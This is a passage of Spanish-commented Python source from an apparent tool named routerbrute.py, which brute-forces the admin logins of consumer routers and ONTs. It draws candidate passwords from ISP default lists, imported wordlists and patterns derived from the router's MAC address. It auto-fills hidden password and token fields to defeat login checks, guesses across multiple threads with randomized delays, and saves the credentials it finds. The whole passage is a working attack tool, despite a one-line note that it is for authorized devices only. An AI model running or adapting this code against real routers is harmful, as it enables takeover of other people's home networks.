        # patrones literales que no requieren contexto
        for t in (args.pattern or []):
            if "{" not in t:
                add_p(t)

    # listas por ISP (no en modo --derive)
    if not derive_only:
        for isp in isps:
            for p in ISP_PASSWORDS.get(isp, []):
                add_p(p)

    # CSV importados
    for st in csv_data:
        path, cu, cp, nu, _ = st
        np = sum(1 for p in cp if add_p(p))
        st[4] = np
        if not getattr(args, "quiet", False):
            shown = os.path.relpath(path)
            if shown.startswith(".."):
                shown = path
            print("[*] CSV %s: +%d usuarios, +%d contraseñas"
                  % (shown, nu, np))

    # genéricos
    if not derive_only:
        for p in GENERIC_PASSWORDS:
            add_p(p)

    return users, pws


# ------------------------------ transporte ---------------------------------

def make_session(args):
    s = requests.Session()
    s.verify = False
    s.mount("https://", LegacyTLSAdapter())
    s.headers["User-Agent"] = args.agent
    if args.cookie:
        s.headers["Cookie"] = args.cookie
    for h in (args.header or []):
        if ":" in h:
            k, v = h.split(":", 1)
            s.headers[k.strip()] = v.strip()
    return s


def js_redirect(html, base):
    """Sigue una redirección hecha con JavaScript (location.replace/href)."""
    for rx in (r"location\.replace\s*\(\s*[\"']([^\"']+)[\"']",
               r"location\.href\s*=\s*[\"']([^\"']+)[\"']",
               r"window\.location\s*=\s*[\"']([^\"']+)[\"']",
               r"location\s*=\s*[\"']([^\"']+)[\"']"):
        m = re.search(rx, html or "", re.I)
        if m:
            dst = urllib.parse.urljoin(base, m.group(1))
            if dst != base:
                return dst
    return None


def _find_login_form(text):
    fp = FormParser()
    fp.feed(text or "")
    for f in fp.forms:
        if any(fl["type"] == "password"
               or re.search(r"pass|clave|pwd|contras", fl["name"], re.I)
               for fl in f["fields"]):
            return f
    return fp.forms[0] if fp.forms else None


def parse_login(session, url, timeout):
    r = session.get(url, timeout=timeout, allow_redirects=True)
    form = _find_login_form(r.text)
    for _ in range(2):
        if form is not None:
            break
        dst = js_redirect(r.text, r.url)
        if not dst:
            break
        r = session.get(dst, timeout=timeout, allow_redirects=True)
        form = _find_login_form(r.text)
    return form, r


def pick_fields(form, args):
    fields = form["fields"]
    uf, pf = args.user_field, args.pass_field
    if not pf:
        # 1) input visible type=password; si el form trae hidden tipo
        #    Password1/Password2 antes (ONTs Skyworth), se elige el real.
        for fl in fields:
            if fl["type"] == "password":
                pf = fl["name"]
                break
    if not pf:
        for fl in fields:
            if fl["type"] != "hidden" and \
                    re.search(r"pass|clave|pwd|contras", fl["name"], re.I):
                pf = fl["name"]
                break
    if not pf:
        for fl in fields:
            if re.search(r"pass|clave|pwd|contras", fl["name"], re.I):
                pf = fl["name"]
                break
    if not uf:
        for fl in fields:
            n = fl["name"].lower()
            if fl["type"] in ("text", "email", "tel", "number") and \
                    re.search(r"user|login|cuenta|account|usuario|email|correo|name", n):
                uf = fl["name"]
                break
        if not uf:
            for fl in fields:
                if fl["type"] in ("text", "email") and fl["name"] != pf:
                    uf = fl["name"]
                    break
    return uf, pf


def attempt_form(session, page_url, args, uf, pf, user, pw):
    form, r0 = parse_login(session, page_url, args.timeout)
    if form is None:
        return r0
    base = r0.url
    action = urllib.parse.urljoin(base, form["action"] or base)
    # Algunos ONTs (p.ej. Skyworth de Claro) completan por JavaScript campos
    # ocultos justo antes del submit: Password1/Password2 = Password y
    # token = getCookie("TOKEN"). Si no se hace, el POST llega con Password
    # vacío y token vacío y el panel rechaza incluso credenciales válidas.
    cookies = {c.name.lower(): c.value for c in session.cookies}
    fill_pw_re = re.compile(
        r"^(?:password|passwd|pwd|pass|clave|contrasena|contraseña)\d+$", re.I)
    token_fields = ("token", "csrf_token", "csrf", "authenticity_token", "_token")
    data = []
    for fl in form["fields"]:
        n, t, v = fl["name"], fl["type"], fl["value"] or ""
        if t in ("submit", "button", "reset", "image"):
            continue
        if n == uf:
            data.append((n, user))
        elif n == pf:
            data.append((n, pw))
        elif not v and t == "hidden" and fill_pw_re.match(n):
            data.append((n, pw))
        elif not v and n.lower() in token_fields and n.lower() in cookies:
            data.append((n, cookies[n.lower()]))
        else:
            data.append((n, v))
    for e in (args.extra_field or []):
        if "=" in e:
            k, v = e.split("=", 1)
            data.append((k, v))
    if form["method"].upper() == "POST":
        return session.post(action, data=data, timeout=args.timeout,
                            allow_redirects=True)
    return session.get(action, params=data, timeout=args.timeout,
                       allow_redirects=True)


def looks_success(resp, baseline, args):
    if resp is None:
        return False
    text = resp.text
    if args.success_regex and re.search(args.success_regex, text, re.I):
        return True
    if args.fail_regex and re.search(args.fail_regex, text, re.I):
        return False
    # marcador JS de éxito de ONT (p.ej. Skyworth: userPSWST(1))
    if ONT_SUCCESS_RE.search(text):
        return True

    # El fallo explícito manda aunque la página contenga palabras genéricas
    # como "wireless" o "configuration" (evita falsos positivos).
    if DEFAULT_FAIL_RE.search(text):
        return False
    if baseline is not None and resp.url != baseline.url and \
            not re.search(r"login|signin|error|auth|index[^/]*\.(php|html?)$", resp.url, re.I):
        return True
    if DEFAULT_SUCCESS_RE.search(text):
        return True
    if baseline is not None:
        lb = max(len(baseline.text), 1)
        if abs(len(text) - lb) > max(400, int(0.35 * lb)):
            return True
    return False


# --------------------------------- motor -----------------------------------

def detect_mode(args, session):
    if args.mode in ("form", "basic"):
        return args.mode
    url = args.login_url or args.url
    try:
        form, r = parse_login(session, url, args.timeout)
    except requests.RequestException as e:
        raise SystemExit("[-] no se pudo conectar a %s: %s" % (url, e))
    if form is not None:
        return "form"
    if r.status_code == 401 and "basic" in r.headers.get("WWW-Authenticate", "").lower():
        return "basic"
    return "basic"


def main():
    ap = argparse.ArgumentParser(
        description="Fuerza bruta de credenciales de administración de routers "
                    "(solo equipos propios o autorizados)")
    ap.add_argument("-u", "--url",
                    help="URL del panel del router, p.ej. http://192.168.1.1")
    ap.add_argument("--login-url", help="URL de la página de login si es distinta de -u")
    ap.add_argument("--mode", choices=["auto", "form", "basic"], default="auto")
    ap.add_argument("--detect", action="store_true",
                    help="solo identificar el operador (y fabricante) y salir; "
                         "no prueba credenciales")
    ap.add_argument("--auto", action="store_true",
                    help="flujo automático: identifica la MAC del router "
                         "(panel/SSID/vecinos), normaliza sus últimos 6 hex, "
                         "detecta operador y fabricante, y prueba primero las "
                         "credenciales derivadas de esa MAC "
                         "(p.ej. Claro: Wifi@<MAC6> / W1f1s3t.<MAC4>)")
    ap.add_argument("--derive", "--only-derived", dest="derive", action="store_true",
                    help="prueba SOLO las credenciales derivadas de la MAC/SSID "
                         "(plantillas del perfil y variantes ±1..±3 de la MAC) y "
                         "termina; no recorre listas fijas, genéricas ni CSV. "
                         "Implica --auto")

    ap.add_argument("--user", action="append", help="usuario fijo (repetible)")
    ap.add_argument("--users-file", help="fichero de usuarios, uno por línea")
    ap.add_argument("--password", action="append", help="contraseña fija (repetible)")
    ap.add_argument("--passwords-file", action="append",
                    help="fichero de contraseñas (repetible)")
    ap.add_argument("--csv", action="append", metavar="CSV",
                    help="CSV de credenciales: ruta o alias de wordlists/ "
                         "(many-passwords, defaultcreds, drumworks, seclists); repetible")
    ap.add_argument("--mac", help="MAC del router/ONT (12 hex) o sus últimos 6")
    ap.add_argument("--ssid", help="SSID de la red (opcional, para patrones {SSID})")
    ap.add_argument("--user-pattern", action="append",
                    help="plantilla de usuario extra, p.ej. 'Wifi@{MAC6}'")
    ap.add_argument("--isp", default=None,
                    help="ISPs: all | auto (detecta el operador) | "
                         "tigo,une,movistar,claro,etb,wom,virgin")
    ap.add_argument("--pattern", action="append",
                    help="plantilla extra, p.ej. 'CPE#{MAC6}' o 'Clave{SSID4}'")

    ap.add_argument("--user-field", help="name del campo usuario (autodetecta)")
    ap.add_argument("--pass-field", help="name del campo contraseña (autodetecta)")
    ap.add_argument("--extra-field", action="append",
                    help="campo extra 'nombre=valor' para el POST (repetible)")
    ap.add_argument("--cookie", help="cookie a enviar")
    ap.add_argument("-H", "--header", action="append", help="header extra 'Clave: valor'")
    ap.add_argument("--agent", default="Mozilla/5.0 (X11; Linux x86_64) routerbrute.py/1.0")

    ap.add_argument("--success-regex", help="regex que indica login correcto")
    ap.add_argument("--fail-regex", help="regex que indica login fallido")

    ap.add_argument("--threads", type=int, default=2)
    ap.add_argument("--delay", type=float, default=0.2, help="pausa entre intentos")
    ap.add_argument("--jitter", type=float, default=0.1, help="aleatoriedad extra de la pausa")
    ap.add_argument("--timeout", type=float, default=10.0)
    ap.add_argument("--max-attempts", type=int, default=0, help="0 = sin límite")
    ap.add_argument("--stop-on-lockout", action="store_true",
                    help="detener si el router responde con bloqueo/429")
    ap.add_argument("--lockout-wait", type=float, default=10.0,
                    help="segundos de espera si hay bloqueo y no se para")

    ap.add_argument("--gen", action="store_true",
                    help="solo generar y mostrar usuarios/contraseñas y salir")
    ap.add_argument("--dry-run", action="store_true",
                    help="hacer un intento de prueba y mostrar la respuesta")
    ap.add_argument("--output", default="routerbrute-found.json",
                    help="fichero JSON con credenciales encontradas")
    ap.add_argument("--verbose", action="store_true")
    ap.add_argument("--quiet", action="store_true")
    args = ap.parse_args()
    if args.isp is None:
        args.isp = "auto" if (args.auto or args.derive) else "all"

    if not args.url and not (args.detect or args.gen):
        raise SystemExit("[-] falta -u/--url (solo --detect/--gen pueden ir sin URL)")

    session = make_session(args)
    operator = None
    isp_auto = args.isp.strip().lower() in ("auto", "detect")
    if args.detect or args.auto or args.derive or isp_auto:
        operator = detect_operator(session, args.login_url or args.url, args)
        if args.detect:
            print_operator_report(operator, args)
            return
        if operator.get("error"):
            print("[!] no se pudo identificar el operador: %s; se usan todos los ISPs"
                  % operator["error"], file=sys.stderr)
        else:
            print_operator_report(operator, args)
            if isp_auto and operator.get("isp"):
                args.isp = operator["isp"]

    auto_pairs = []
    if args.auto or args.derive:
        mac6, mac_src, mac_full = resolve_auto_mac(args, operator)
        if not mac6:
            print("[!] %s: no se pudo identificar la MAC del router "
                  "(panel/SSID/vecinos); usa --mac o --ssid"
                  % ("--derive" if args.derive else "--auto"), file=sys.stderr)
        else:
            if not args.mac:
                args.mac = mac6
            if not args.quiet:
                det = ("  (MAC completa %s)" % mac_full
                       if mac_full and len(mac_full) == 12 else "")
                print("[*] MAC router   : %s%s  [fuente: %s]"
                      % (mac6, det, mac_src))
            auto_pairs = auto_priority_pairs(args, mac6, parse_isp(args.isp))
            if auto_pairs and not args.quiet:
                print("[*] par derivado: %s / %s%s"
                      % (auto_pairs[0][0], auto_pairs[0][1],
                         "  (+%d variantes MAC)" % (len(auto_pairs) - 1)
                         if len(auto_pairs) > 1 else ""))

    users, pws = build_candidates(args)

    uset, pset = set(users), set(pws)
    prio_in_cart = sum(1 for (u, p) in auto_pairs if u in uset and p in pset)
    total = len(auto_pairs) + len(users) * len(pws) - prio_in_cart

    if args.gen:
        if auto_pairs:
            print("[*] Pares derivados de la MAC (orden de intento):")
            for u, p in auto_pairs:
                print("   %s / %s" % (u, p))
        print("[*] Usuarios (%d):" % len(users))
        for u in users:
            print("   " + u)
        print("[*] Contraseñas (%d):" % len(pws))
        for p in pws:
            print("   " + p)
        print("[*] Combinaciones: %d" % total)
        return

    if not users or not pws:
        raise SystemExit("[-] diccionario vacío")

    page_url = args.login_url or args.url
    mode = detect_mode(args, session)

    # contexto de depuración de campos
    uf = pf = None
    form_ctx = None
    baseline = None

    if mode == "form":
        try:
            form, r0 = parse_login(session, page_url, args.timeout)
        except requests.RequestException as e:
            raise SystemExit("[-] no se pudo abrir el login: %s" % e)
        if form is None:
            raise SystemExit("[-] no se encontró formulario de login en %s" % page_url)
        uf, pf = pick_fields(form, args)
        if not uf or not pf:
            raise SystemExit("[-] no se pudieron identificar campos usuario/contraseña "
                             "(usa --user-field / --pass-field). Campos: %s"
                             % ", ".join(f["name"] for f in form["fields"]))
        form_ctx = form
        baseline = attempt_form(session, page_url, args, uf, pf,
                                "__rb_invalid_user__", "__rb_invalid_pass__")
        if baseline is None:
            raise SystemExit("[-] falló el intento base")
    else:
        try:
            r0 = session.get(args.url, timeout=args.timeout, allow_redirects=True)
        except requests.RequestException as e:
            raise SystemExit("[-] no se pudo conectar: %s" % e)
        if r0.status_code not in (401, 403):
            print("[!] la URL respondió %d sin autenticación; puede que no haya login Basic."
                  % r0.status_code)

    if not args.quiet:
        print("[*] objetivo : %s" % args.url)
        print("[*] modo     : %s%s"
              % (mode, "  (solo derivadas de la MAC/SSID)" if args.derive else ""))
        if mode == "form":
            print("[*] formulario: %s %s  (campos: %s / %s)"
                  % (form_ctx["method"].upper(),
                     urllib.parse.urljoin(page_url, form_ctx["action"] or page_url),
                     uf, pf))
        print("[*] usuarios : %d | contraseñas: %d | combinaciones: %d"
              % (len(users), len(pws), total))

    if args.dry_run:
        u, p = (auto_pairs[0] if auto_pairs else (users[0], pws[0]))
        s2 = make_session(args)
        if mode == "basic":
            r = s2.get(args.url, auth=(u, p), timeout=args.timeout, allow_redirects=True)
            print("[dry-run] %s/%s -> HTTP %s (%d bytes) url=%s"
                  % (u, p, r.status_code, len(r.text), r.url))
        else:
            r = attempt_form(s2, page_url, args, uf, pf, u, p)
            ok_dry = looks_success(r, baseline, args)
            print("[dry-run] %s/%s -> HTTP %s (%d bytes) url=%s success=%s"
                  % (u, p, r.status_code if r is not None else "?",
                     len(r.text) if r is not None else 0,
                     r.url if r is not None else "?", ok_dry))
            print("[+] DRY-RUN: credenciales VÁLIDAS -> usuario %s / contraseña %s"
                  % (u, p) if ok_dry else
                  "[-] DRY-RUN: credenciales no válidas -> %s / %s" % (u, p),
                  flush=True)
            if r is not None:
                print("[dry-run] primeras líneas:")
                print("    " + " ".join(r.text.split())[:300])
        return

    if args.max_attempts and total > args.max_attempts:
        total = args.max_attempts

    def cred_iter():
        n = 0
        tried_prio = set()
        for pair in auto_pairs:
            if args.max_attempts and n >= args.max_attempts:
                return
            tried_prio.add(pair)
            yield pair
            n += 1
        for u in users:
            for p in pws:
                if (u, p) in tried_prio:
                    continue
                if args.max_attempts and n >= args.max_attempts:
                    return
                yield (u, p)
                n += 1

    it = cred_iter()

    stop = threading.Event()
    lock = threading.Lock()
    found = []
    state = {"attempts": 0, "errors": 0, "last_lock": 0.0}
    t_start = time.time()
    tlock = threading.Lock()

    def next_cred():
        with tlock:
            try:
                return next(it)
            except StopIteration:
                return None

    def resolve_confirm(u, p):
        s2 = make_session(args)
        if mode == "basic":
            r = s2.get(args.url, auth=(u, p), timeout=args.timeout,
                       allow_redirects=True)
            return r, r.status_code not in (401, 403), r.status_code, len(r.text), r.url
        r = attempt_form(s2, page_url, args, uf, pf, u, p)
        return r, looks_success(r, baseline, args), \
            (r.status_code if r is not None else 0), \
            (len(r.text) if r is not None else 0), \
            (r.url if r is not None else "?")

    def worker():
        s = make_session(args)
        while not stop.is_set():
            pair = next_cred()
            if pair is None:
                return
            u, p = pair

            # pausa educada
            if args.delay or args.jitter:
                time.sleep(args.delay + random.uniform(0, args.jitter))

            ok = False
            resp = None
            try:
                if mode == "basic":
                    resp = s.get(args.url, auth=(u, p), timeout=args.timeout,
                                 allow_redirects=True)
                    ok = resp.status_code not in (401, 403)
                else:
                    resp = attempt_form(s, page_url, args, uf, pf, u, p)
                    if resp is None:
                        with lock:
                            state["errors"] += 1
                        continue
                    ok = looks_success(resp, baseline, args)
            except requests.RequestException:
                with lock:
                    state["errors"] += 1
                continue

            with lock:
                state["attempts"] += 1
                n = state["attempts"]
                errors = state["errors"]

            if args.verbose:
                with lock:
                    print("  [%d/%d] %s / %s -> %s %db %s%s"
                          % (n, total, u, p,
                             getattr(resp, "status_code", "?"),
                             len(resp.text) if resp is not None else 0,
                             getattr(resp, "url", "?"),
                             "  <-- CANDIDATO" if ok else ""),
                          flush=True)

            # bloqueo / rate limit
            if resp is not None and (resp.status_code == 429 or LOCKOUT_RE.search(resp.text)):
                with lock:
                    now = time.time()
                    if now - state["last_lock"] > 3:
                        state["last_lock"] = now
                        print("[!] posible bloqueo/rate-limit detectado (%s / %d)"
                              % (u, resp.status_code), flush=True)
                if args.stop_on_lockout:
                    stop.set()
                    return
                time.sleep(args.lockout_wait)
                continue

            if errors >= 30:
                with lock:
                    if not stop.is_set():
                        print("[-] demasiados errores de red; deteniendo", flush=True)
                stop.set()
                return

            if ok:
                # confirmar con una sesión nueva e independiente
                r2, ok2, code, size, url = resolve_confirm(u, p)
                if ok2:
                    with lock:
                        if not any(f["user"] == u and f["password"] == p for f in found):
                            found.append({"user": u, "password": p, "url": url})
                            print("\n[+] CREDENCIALES ENCONTRADAS: %s / %s  (%s %db)"
                                  % (u, p, code, size), flush=True)
                    stop.set()
                    return
                elif args.verbose:
                    with lock:
                        print("  [~] falso positivo descartado: %s / %s" % (u, p))

            if not args.quiet and n % 50 == 0:
                with lock:
                    print("[*] progreso: %d/%d  (%.1fs)"
                          % (n, total, time.time() - t_start), flush=True)

    if not args.quiet:
        print("[*] lanzando %d hilo(s)..." % max(1, args.threads))

    threads = [threading.Thread(target=worker, daemon=True)
               for _ in range(max(1, args.threads))]
    try:
        for t in threads:
            t.start()
        for t in threads:
            t.join()
    except KeyboardInterrupt:
        stop.set()
        print("\n[!] interrumpido por el usuario", flush=True)

    elapsed = time.time() - t_start
    if not args.quiet:
        print("[*] fin: %d intentos en %.1fs (%.1f intentos/s), %d error(es)"
              % (state["attempts"], elapsed,
                 state["attempts"] / max(elapsed, 0.001), state["errors"]))

    result = {
        "url": args.url,
        "mode": mode,
        "attempts": state["attempts"],
        "elapsed_seconds": round(elapsed, 2),
        "isps": parse_isp(args.isp),
        "operator": ({"isp": operator.get("isp"), "vendor": operator.get("vendor"),
                      "score": operator.get("score"), "title": operator.get("title")}
                     if operator and not operator.get("error") else None),
        "mac": args.mac,
        "users_tried": len(users),
        "passwords_tried": len(pws),
        "found": found,
    }
    saved = False
    try:
        with open(args.output, "w", encoding="utf-8") as fh:
            json.dump(result, fh, indent=2, ensure_ascii=False)
        saved = True
        if not args.quiet:
            print("[*] resultado guardado en %s" % args.output)
    except OSError as e:
        print("[!] no se pudo guardar %s: %s" % (args.output, e), file=sys.stderr)

    if found:
        report_found(found, args.output if saved else None)
    else:
        print("[-] sin credenciales válidas en el diccionario probado")
        sys.exit(1)


if __name__ == "__main__":
    main()
